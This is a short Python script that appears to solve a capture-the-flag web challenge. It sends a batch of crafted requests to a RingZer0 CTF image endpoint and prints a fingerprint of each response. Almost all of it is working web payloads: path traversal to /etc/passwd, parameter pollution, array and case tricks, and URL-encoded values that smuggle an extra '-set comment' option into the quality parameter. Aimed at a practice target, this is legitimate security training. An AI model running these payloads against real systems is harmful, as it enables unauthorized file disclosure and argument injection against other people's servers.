#!/usr/bin/env python3
import hashlib
import re

import requests

ROOT = "http://challenges.ringzer0ctf.com:10327/getimage.php"

URLS = [
    ROOT + "?id=1&quality=75&quality=-verbose",
    ROOT + "?id=1&quality=-verbose&quality=75",
    ROOT + "?id=1&id=../../etc/passwd&quality=75",
    ROOT + "?id=../../etc/passwd&id=1&quality=75",
    ROOT + "?id=1&quality[]=75",
    ROOT + "?id[]=1&quality=75",
    ROOT + "?id=1&Quality=75",
    ROOT + "?ID=1&quality=75",
    ROOT + "?id=1&quality=%37%35%20-set%20comment%20CODEX",
    ROOT + "?id=1&quality=75%2520-set%2520comment%2520CODEX",
    ROOT + "?id=1%252f..%252f..%252fetc%252fpasswd&quality=75",
]

for url in URLS:
    r = requests.get(url, timeout=8)
    comment = re.search(rb"Photo ID [^\xff]+", r.content[:160])
    ascii_prefix = re.sub(rb"[^ -~\n\r\t]", b".", r.content[:180]).decode("latin1", "replace").replace("\n", "\\n")
    print(url.replace(ROOT, ""), r.status_code, r.headers.get("content-type"), len(r.content), hashlib.sha256(r.content).hexdigest()[:12], comment.group(0).decode("latin1") if comment else "", ascii_prefix[:120])
